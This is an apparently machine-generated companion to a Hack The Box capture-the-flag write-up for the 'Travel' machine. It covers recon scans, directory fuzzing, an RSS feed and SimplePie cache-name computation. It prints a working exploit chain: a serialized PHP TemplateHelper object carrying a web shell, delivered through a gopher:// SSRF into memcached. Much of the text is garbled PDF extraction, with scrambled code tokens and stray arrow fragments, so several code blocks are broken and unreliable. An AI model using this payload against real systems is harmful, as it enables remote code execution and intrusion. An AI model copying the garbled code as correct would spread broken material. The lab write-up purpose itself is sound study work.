# Travel - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D26F45313C7E8D5`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Travel/travel-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Travel/travel-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Travel - Write-up.

## Concept

Reproduce the documented solution for Travel - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Travel - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- scan:
- I’ll try to find some sub-directories or pages:
- Nothing on the HTTP site. But we didn’t found many thing either for the HTTPS website:
- The feed URL is: http://blog.travel.htb/feed/

## Tools

nmap, ffuf, curl, netcat, python, file, john, git, docker

## Phases

### recon: scan:

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.023s latency).
Not shown: 65532 closed ports
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 8.2p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
80/tcp open http
nginx 1.17.6
| http-methods:
|_ Supported Methods: GET HEAD
|_http-server-header: nginx/1.17.6
|_http-title: Travel.HTB
443/tcp open ssl/http nginx 1.17.6
| http-methods:
|_ Supported Methods: GET HEAD
|_http-server-header: nginx/1.17.6
|_http-title: Travel.HTB - SSL coming soon.
| ssl-cert: Subject: commonName=www.travel.htb/organizationName=Travel.HTB/countryName=UK
| Subject Alternative Name: DNS:www.travel.htb, DNS:blog.travel.htb, DNS:blog-dev.travel.htb
| Issuer: commonName=www.travel.htb/organizationName=Travel.HTB/countryName=UK
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
```

**Expected:** # Nmap 7.80 scan initiated Fri Jul 31 19:52:02 2020 as: nmap -p- -sSVC -oA nmap_full -v
{target_ip}

### analysis: I’ll try to find some sub-directories or pages:

→ , → , , →

**Expected:** $ ffuf -u http://www.travel.htb/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e
...
.txt,.html,.php
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.2.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://www.travel.htb/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt
...
:: Extensions
: .txt .html .php
:: Follow redirects : true

### analysis: Nothing on the HTTP site. But we didn’t found many thing either for the HTTPS website:

→ , → , , → → ,

**Expected:** $ ffuf -u https://www.travel.htb/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e
...
.txt,.html,.php
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.2.0-git
________________________________________________
...
:: Method
: GET
:: URL
: https://www.travel.htb/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt
...
:: Extensions
: .txt .html .php
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
________________________________________________
...
index.html
[Status: 200, Size: 1123, Words: 104, Lines: 52]
.
[Status: 200, Size: 1123, Words: 104, Lines: 52]
:: Progress: [153068/153068] :: Job [1/1] :: 950 req/sec :: Duration: [0:02:41] :: Errors: 0
::

### analysis: The feed URL is: http://blog.travel.htb/feed/

→ , , → , → , →

**Expected:** xmlns:content=
"http://purl.org/rss/1.0/modules/content/"

...

Travel Blog

href=
"http://blog.travel.htb/feed/"
rel=
"self"
type=
"application/rss+xml"

http://blog.travel.htb

Who doesn't love to travel ?

Thu, 23 Apr 2020 19:27:27 +0000

en-US

hourly

1

https://wordpress.org/?v=5.4

Travel Blog

http://blog.travel.htb/2020/04/13/hello-world/

### analysis: 2020-09-16

, → , →

```python
Mon, 13 Apr 2020 13:19:01 +0000

isPermaLink=
"false"
http://localhost/?p=1
```

### analysis: 2020-09-16 (command 2)

, → , →

```python
Welcome to our Travel Blog. Make sure to check out our new RSS feature coming
fresh from our blog-dev team!
]]>
```

### analysis: It seems we are denied but it’s worth checking if we can leak some files.

, → , →

**Expected:** $ ffuf -u http://blog-dev.travel.htb/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e
...
.txt,.html,.php
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/

### analysis: Then we can serialize it.

→ , → ,

**Expected:** $ php
serialize
.php
2
>/dev/
| tr -d
'\n'
null
:
14
:
"TemplateHelper"
:
2
:{s:
20
:
"TemplateHelperfile"
;
s:
9
:
"noraj.php"
;
s:
20
:
"TemplateHelperdata"
;
s:
113
:
"
";
= (
['cmd']); system(
); echo
$_REQUEST
$cmd
$_REQUEST
$cmd
...
"

"; die; }?>"
;
}

### exploitation: So let’s try with a shell not using quotes:

, →

**Expected:** system
(
[
1
]);

...
$ php serialize.php 2>/dev/null | tr -d '\n'
O:14:"TemplateHelper":2:{s:20:"TemplateHelperfile";s:9:"noraj.php";s:20:"TemplateHelperdata";s:26:"";}
...
gopher://127.0.0.1:11211/_%0d%0aset%20SpyD3r%204%200%20128%0d%0aO:14:%22TemplateHelper%22:2:%7Bs:20:%22TemplateHelperfile%22%3Bs:9:%22noraj.php%22%3Bs:20:%22TemplateHelperdata%22%3Bs:26:%22%3C%3Fphp%20system%28%24_GET%5B1%5D%29%3B%20%3F%3E%22%3B%7D%0d%0a

### analysis: https://github.com/simplepie/simplepie/blob/ae49e2201b6da9c808e5dac437aca356a11831b4/library/SimplePie.php#L1377

→ ,

**Expected:** =
->registry->call
(
'Cache'
,
'get_handler'
,
(
->cache_location
,
$cache
$this
array
$this
call_user_func
(
->cache_name_function
,
),
'spc'
));
$this
$url

### analysis: https://github.com/simplepie/simplepie/blob/ae49e2201b6da9c808e5dac437aca356a11831b4/library/SimplePie.php#L1714

, →

**Expected:** =
->registry->call
(
'Cache'
,
'get_handler'
,
(
->cache_location
,
$cache
$this
array
$this
call_user_func
(
->cache_name_function
,
->url
),
'spc'
));
$this
$file

### analysis: one http://www.travel.htb/newsfeed/customfeed.xml is used instead. We can compute it like that:

→ ,

**Expected:** $ printf %s "$(printf %s 'http://www.travel.htb/newsfeed/customfeed.xml' | md5sum | cut -d ' '
-f 1):spc" | md5sum | cut -d ' ' -f 1
...
4e5612ba079c530a6b1f148c0b352241

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Travel/travel-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Travel/travel-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
